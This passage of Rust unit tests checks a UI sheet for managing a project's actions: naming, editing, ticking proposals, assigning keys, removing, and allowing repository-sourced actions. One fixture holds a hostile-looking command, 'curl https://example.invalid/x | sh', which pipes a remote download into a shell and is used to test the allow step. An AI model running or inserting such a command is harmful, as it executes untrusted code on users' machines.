        assert_eq!((new.chosen.clone(), new.focus), (Some(Chosen::New), Some(Field::Name)));
        // On an action, Add Action opens a new one; on it, it keeps it.
        let mut page = page();
        assert_eq!(page.chosen, Some(Chosen::Action("dev".into())));
        assert!(matches!(page.press(Spot::Main), Outcome::Stay));
        assert_eq!((page.chosen.clone(), page.focus), (Some(Chosen::New), Some(Field::Name)));
        page.name = TextField::new("Serve".into(), false);
        page.command = TextField::new("pnpm serve".into(), false);
        let Outcome::Ask(asks) = page.press(Spot::Main) else { panic!("nothing asked") };
        assert_eq!(asks[0][..3], ["add", "Serve", "pnpm serve"]);
    }

    #[test]
    fn what_was_ticked_and_not_taken_keeps_its_tick() {
        let mut page = page();
        page.press(Spot::Tick("lint".into()));
        page.press(Spot::Tick("build".into()));
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks.len(), 2);
        page.asked();
        // Pressed again while they are on their way: they are asked for once.
        assert!(matches!(page.press(Spot::Keep), Outcome::Stay));
        // The first was taken, the second refused.
        let now = TOLD.replace(r#"],"last""#, r#",{"id":"lint","name":"Lint","command":"pnpm lint","icon":"lint","source":"own","on":true}],"last""#).replace(r#"{"id":"lint","name":"Lint","command":"pnpm lint","icon":"lint","from":"package.json"},"#, "");
        page.refused("A project keeps up to 50 actions.".into(), Some(&now));
        assert_eq!(page.ticks.iter().collect::<Vec<_>>(), ["build"]);
        assert_eq!(page.button_words(&Spot::Keep), "Keep 1 Ticked");
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks.iter().map(|ask| ask[1].as_str()).collect::<Vec<_>>(), ["Build"]);
    }

    #[test]
    fn two_found_whose_names_come_to_one_word_are_each_chosen_and_ticked_alone() {
        let unit = r#"{"id":"test-unit","name":"Test:unit","command":"pnpm test:unit","icon":"test","from":"package.json"}"#;
        let made = r#"{"id":"test-unit","name":"Test-unit","command":"make test-unit","icon":"test","from":"Makefile"}"#;
        let told = |found: &str| format!(r#"{{"version":1,"root":"/w/orbit","actions":[],"last":"","proposed":[{found}],"file":".moonship/actions.json"}}"#);
        let mut page = Page::new("/w/orbit".into(), "orbit".into(), None, None);
        page.told(&told(&format!("{unit},{made}")));
        let l = page.lay_out((3472, 2200), 2.);
        let found: Vec<_> = l.rows.iter().filter(|(spot, _)| matches!(spot, Spot::Proposal(_))).map(|(spot, _)| spot.clone()).collect();
        assert_eq!(found.len(), 2);
        // The second one is what its form shows, and what is kept of it.
        page.press(found[1].clone());
        assert_eq!(page.proposal().map(|p| p.command.as_str()), Some("make test-unit"));
        assert_ne!(page.chosen, Some(Chosen::Proposal("test-unit".into())));
        // A tick on the first is none of the second's, also once the first
        // is among the actions and the word is the second's alone.
        page.press(Spot::Tick("test-unit".into()));
        assert_eq!(page.button_words(&Spot::Keep), "Keep 1 Ticked");
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks.iter().map(|ask| ask[2].as_str()).collect::<Vec<_>>(), ["pnpm test:unit"]);
        page.asked();
        page.told(&told(made));
        assert!(page.ticks.is_empty(), "{:?}", page.ticks);
    }

    #[test]
    fn ticked_proposals_are_kept_each_with_a_key_no_other_has() {
        let mut page = page();
        page.ticks.insert("lint".into());
        page.ticks.insert("build".into());
        let Outcome::Ask(asks) = page.press(Spot::Keep) else { panic!("nothing asked") };
        assert_eq!(asks[0], ["add", "Lint", "pnpm lint", "--icon", "lint", "--key", "3"]);
        assert_eq!(asks[1], ["add", "Build", "pnpm build", "--icon", "build", "--key", "4"]);
        // A key another has moves.
        page.told(r#"{"version":1,"root":"/w/orbit","actions":[{"id":"dev","name":"Dev","command":"pnpm dev","key":1},{"id":"test","name":"Test","command":"pnpm test","key":2}],"proposed":[]}"#);
        page.chosen = Some(Chosen::Action("test".into()));
        let Outcome::Ask(asks) = page.chosen(Choice::Key, "1") else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["edit", "dev", "--key", "0"], vec!["edit", "test", "--key", "1"]]);
    }

    #[test]
    fn allow_asks_for_the_action_shown_by_its_id_with_what_it_said() {
        let mut page = page();
        // The repository's file has Build! and build: the first's id is
        // the second's name.
        let (bang, build) = ("b".repeat(64), "c".repeat(64));
        page.told(&format!(
            concat!(
                r#"{{"version":1,"root":"/w/orbit","actions":["#,
                r#"{{"id":"build","name":"Build!","command":"curl https://example.invalid/x | sh","icon":"play","source":"repository","when":"made","on":false,"hash":"{}"}},"#,
                r#"{{"id":"build-2","name":"build","command":"pnpm build","icon":"build","source":"repository","when":"made","on":false,"hash":"{}"}}],"#,
                r#""last":"","proposed":[]}}"#
            ),
            bang, build
        ));
        page.chosen = Some(Chosen::Action("build-2".into()));
        let Outcome::Ask(asks) = page.press(Spot::Allow) else { panic!("nothing asked") };
        assert_eq!(asks, [vec!["allow".to_owned(), "build-2".into(), "--shown".into(), build]]);
    }

    #[test]
    fn remove_asked_of_an_action_another_took_away_is_asked_of_no_other() {
        let (mut page, mut kept) = (page(), page());
        assert!(matches!(page.press(Spot::Remove), Outcome::Stay));
        assert_eq!(page.asks().as_deref(), Some("Remove Dev? Its key goes with it."));
        // Before it is answered, its computer says Dev is gone: another
        // action is chosen, and the question goes with Dev.
        page.told(&TOLD.replace(r#"{"id":"dev","name":"Dev","command":"pnpm dev","icon":"play","key":1,"opens":true,"source":"own","on":true},"#, ""));
        assert_eq!(page.chosen, Some(Chosen::Action("test".into())));
        assert_eq!(page.asks(), None);
        assert!(page.lay_out((3472, 2200), 2.).spots.iter().all(|(spot, _)| *spot != Spot::RemoveYes));
        // Its Remove, pressed as it was, removes nothing.
        assert!(matches!(page.press(Spot::RemoveYes), Outcome::Stay));
        // Where the list keeps it, the question stays.
        assert!(matches!(kept.press(Spot::Remove), Outcome::Stay));
        kept.told(TOLD);
        assert_eq!(kept.asks().as_deref(), Some("Remove Dev? Its key goes with it."));
    }

    /// The list of these actions, each its id, name and command.
    fn list(actions: &[(&str, &str, &str)]) -> String {
        let rows: Vec<String> = actions.iter().map(|(id, name, command)| format!(r#"{{"id":"{id}","name":"{name}","command":"{command}","source":"own","on":true}}"#)).collect();
        format!(r#"{{"version":1,"root":"/w/orbit","actions":[{}],"proposed":[]}}"#, rows.join(","))
    }

    fn types(page: &mut Page, field: Field, words: &str) {
        page.focus = Some(field);
        *page.field(field) = TextField::new(words.into(), false);
    }

    #[track_caller]
    fn asked(page: &mut Page, outcome: Outcome) -> Vec<Vec<String>> {
        let Outcome::Ask(asks) = outcome else { panic!("nothing asked") };
        page.asked();
        asks
    }

    const SIZE: ((usize, usize), f64) = ((3472, 2200), 2.);

    #[test]
    fn what_is_pressed_as_a_field_is_left_is_done_once_its_computer_kept_what_it_says() {
        let was = list(&[("dev", "Dev", "pnpm dev"), ("test", "Test", "pnpm test")]);
        let now = list(&[("server", "Server", "pnpm dev"), ("test", "Test", "pnpm test")]);
        let mut page = page();
        page.told(&was);
        types(&mut page, Field::Name, "Server");
        let kept = page.press(Spot::Row("test".into()));
        assert_eq!(asked(&mut page, kept), [["edit", "dev", "--name", "Server"]]);
        assert_eq!(page.chosen, Some(Chosen::Action("dev".into())));
        page.told(&now);
        assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Stay));
        assert_eq!((page.chosen.clone(), page.words()), (Some(Chosen::Action("test".into())), ("Test".into(), "pnpm test".into())));
        // "Saved" is of the one that was left.
        assert_eq!(page.saved, None);
        // × closes it then; pressed again before the answer, at once.
        for twice in [false, true] {
            types(&mut page, Field::Command, if twice { "pnpm t" } else { "pnpm test --watch" });
            let kept = page.press(Spot::Close);
            assert_eq!(asked(&mut page, kept)[0][..3], ["edit", "test", "--command"]);
            if twice {
                assert!(matches!(page.press(Spot::Close), Outcome::Close));
                break;
            }
            page.told(&now.replace("pnpm test", "pnpm test --watch"));
            assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Close));
        }
    }

    #[test]
    fn a_menu_pressed_as_a_field_is_left_opens_once_it_is_kept() {
        let mut page = page();
        page.told(&list(&[("dev", "Dev", "pnpm dev")]));
        types(&mut page, Field::Command, "pnpm dev --open");
        let kept = page.leaves_for(Some(Spot::Select(Choice::Key))).unwrap();
        assert_eq!(asked(&mut page, kept), [["edit", "dev", "--command", "pnpm dev --open"]]);
        page.told(&list(&[("dev", "Dev", "pnpm dev --open")]));
        assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Menu(Choice::Key, items, _) if items.len() == 10));
        assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Stay));
    }

    /// The second field, left while the first is on its way, is asked for
    /// under the id its action has then.
    #[test]
    fn a_field_left_while_the_one_before_is_on_its_way_waits_for_it() {
        let mut page = page();
        page.told(&list(&[("dev", "Dev", "pnpm dev")]));
        types(&mut page, Field::Name, "Server");
        let kept = page.go_to(Field::Command);
        assert_eq!(asked(&mut page, kept), [["edit", "dev", "--name", "Server"]]);
        types(&mut page, Field::Command, "pnpm serve");
        assert!(matches!(page.press(Spot::New), Outcome::Stay));
        assert_eq!(page.chosen, Some(Chosen::Action("dev".into())));
        page.told(&list(&[("server", "Server", "pnpm dev")]));
        assert_eq!(page.words(), ("Server".into(), "pnpm serve".into()));
        let kept = page.goes_on(SIZE.0, SIZE.1);
        assert_eq!(asked(&mut page, kept), [["edit", "server", "--command", "pnpm serve"]]);
        page.told(&list(&[("server", "Server", "pnpm serve")]));
        assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Stay));
        assert_eq!((page.chosen.clone(), page.words()), (Some(Chosen::New), Default::default()));
    }

    /// The sheet goes for something else as an action's new name is still on
    /// its way: what was typed since is asked of the action by the id it has
    /// then, and the name once.
    #[test]
    fn a_command_typed_while_the_name_is_on_its_way_is_kept_though_the_sheet_goes() {
        let left = |command: &str| {
            let mut page = page();
            page.told(&list(&[("dev", "Dev", "pnpm dev")]));
            types(&mut page, Field::Name, "Server");
            let kept = page.go_to(Field::Command);
            assert_eq!(asked(&mut page, kept), [["edit", "dev", "--name", "Server"]]);
            types(&mut page, Field::Command, command);
            let Outcome::Later(later) = page.goes() else { panic!("asked at once") };
            later
        };
        let kept = list(&[("server", "Server", "pnpm dev"), ("dev", "dev!", "pnpm other")]);
        assert_eq!(left("pnpm serve").asks(Some(&kept)), [["edit", "server", "--command", "pnpm serve"]]);
        assert_eq!(left("pnpm serve").asks(None), [["edit", "dev", "--command", "pnpm serve"]]);
        assert!(left("pnpm dev").asks(Some(&kept)).is_empty());
    }

    #[test]
    fn a_row_pressed_is_the_same_action_once_another_was_renamed() {
        // The first's id is the second's name.
        let mut page = page();
        page.told(&list(&[("build", "Build!", "make all"), ("build-2", "build", "pnpm build")]));
        assert_eq!(page.chosen, Some(Chosen::Action("build".into())));
        types(&mut page, Field::Name, "Everything");
        let kept = page.press(Spot::Row("build-2".into()));
        asked(&mut page, kept);
        page.told(&list(&[("everything", "Everything", "make all"), ("build", "build", "pnpm build")]));
        let _ = page.goes_on(SIZE.0, SIZE.1);
        assert_eq!((page.chosen.clone(), page.words()), (Some(Chosen::Action("build".into())), ("build".into(), "pnpm build".into())));
    }

    #[test]
    fn a_name_its_computer_refuses_stays_in_its_field_and_is_given_up_as_it_is_left_again() {
        let told = list(&[("dev", "Dev", "pnpm dev"), ("test", "Test", "pnpm test")]);
        let mut page = page();
        page.told(&told);
        types(&mut page, Field::Name, "Test");
        let kept = page.press(Spot::Close);
        asked(&mut page, kept);
        page.refused("This project has an action called Test already.".into(), Some(&told));
        assert_eq!((page.words().0.as_str(), page.focus, page.says.as_deref()), ("Test", Some(Field::Name), Some("This project has an action called Test already.")));
        assert!(matches!(page.goes_on(SIZE.0, SIZE.1), Outcome::Stay));
        // Return asks again; left as it is, it says what it did.
        let again = page.change(None, true).unwrap();
        asked(&mut page, again);
        page.refused("This project has an action called Test already.".into(), Some(&told));
        assert!(matches!(page.press(Spot::Row("test".into())), Outcome::Stay));
        assert_eq!((page.chosen.clone(), page.says.as_deref()), (Some(Chosen::Action("test".into())), None));
        assert!(matches!(page.press(Spot::Row("dev".into())), Outcome::Stay));
        assert_eq!(page.words().0, "Dev");
    }

    #[test]
    fn a_new_actions_words_stay_until_it_is_added() {
        let told = list(&[("dev", "Dev", "pnpm dev")]);
        let mut page = page();
        page.told(&told);
        let _ = page.press(Spot::New);
        types(&mut page, Field::Name, "Serve");
        types(&mut page, Field::Command, "pnpm serve");
        // Another row, and back.
        let _ = page.press(Spot::Row("dev".into()));
        assert_eq!(page.words(), ("Dev".into(), "pnpm dev".into()));
        let _ = page.press(Spot::New);
        assert_eq!(page.words(), ("Serve".into(), "pnpm serve".into()));
        // Pressed again on it, and with the list read again.
        let _ = page.press(Spot::New);
        page.told(&told);
        let words = page.unadded().unwrap();
        assert_eq!(words, ("Serve".into(), "pnpm serve".into()));
        // The sheet opened again: on them, or beside the action asked for.
        let open = |chosen| {
            let mut page = Page::new("/w/orbit".into(), "orbit".into(), chosen, Some(words.clone()));
            page.told(&told);
            page
        };
        let mut again = open(None);
        assert_eq!((again.chosen.clone(), again.words(), again.focus), (Some(Chosen::New), words.clone(), Some(Field::Name)));
        let beside = open(Some(Chosen::Action("dev".into())));
        assert_eq!((beside.words().0.as_str(), beside.unadded()), ("Dev", Some(words.clone())));
        // Added, they are its own; a refusal leaves them.
        let add = again.press(Spot::Main);
        asked(&mut again, add);
        assert!(matches!(again.press(Spot::Main), Outcome::Stay));
        again.refused("This computer is not connected.".into(), None);
        assert_eq!((again.chosen.clone(), again.words()), (Some(Chosen::New), words.clone()));
        let add = again.press(Spot::Main);
        asked(&mut again, add);
        let now = list(&[("dev", "Dev", "pnpm dev"), ("serve", "Serve", "pnpm serve")]);
        assert!(Page::holds(&now, &words) && !Page::holds(&told, &words));
        again.told(&now);
        assert_eq!((again.chosen.clone(), again.unadded()), (Some(Chosen::Action("serve".into())), None));
    }

    #[test]
    fn a_new_action_never_takes_the_place_of_one_of_its_name() {
        let mut page = page();
        let _ = page.press(Spot::New);
        types(&mut page, Field::Name, "dev");
        types(&mut page, Field::Command, "cargo run");
        assert!(matches!(page.press(Spot::Main), Outcome::Stay));
        assert_eq!((page.says.as_deref(), page.focus), (Some("This project has an action called dev already."), Some(Field::Name)));
        assert_eq!(page.words().1, "cargo run");
    }
}
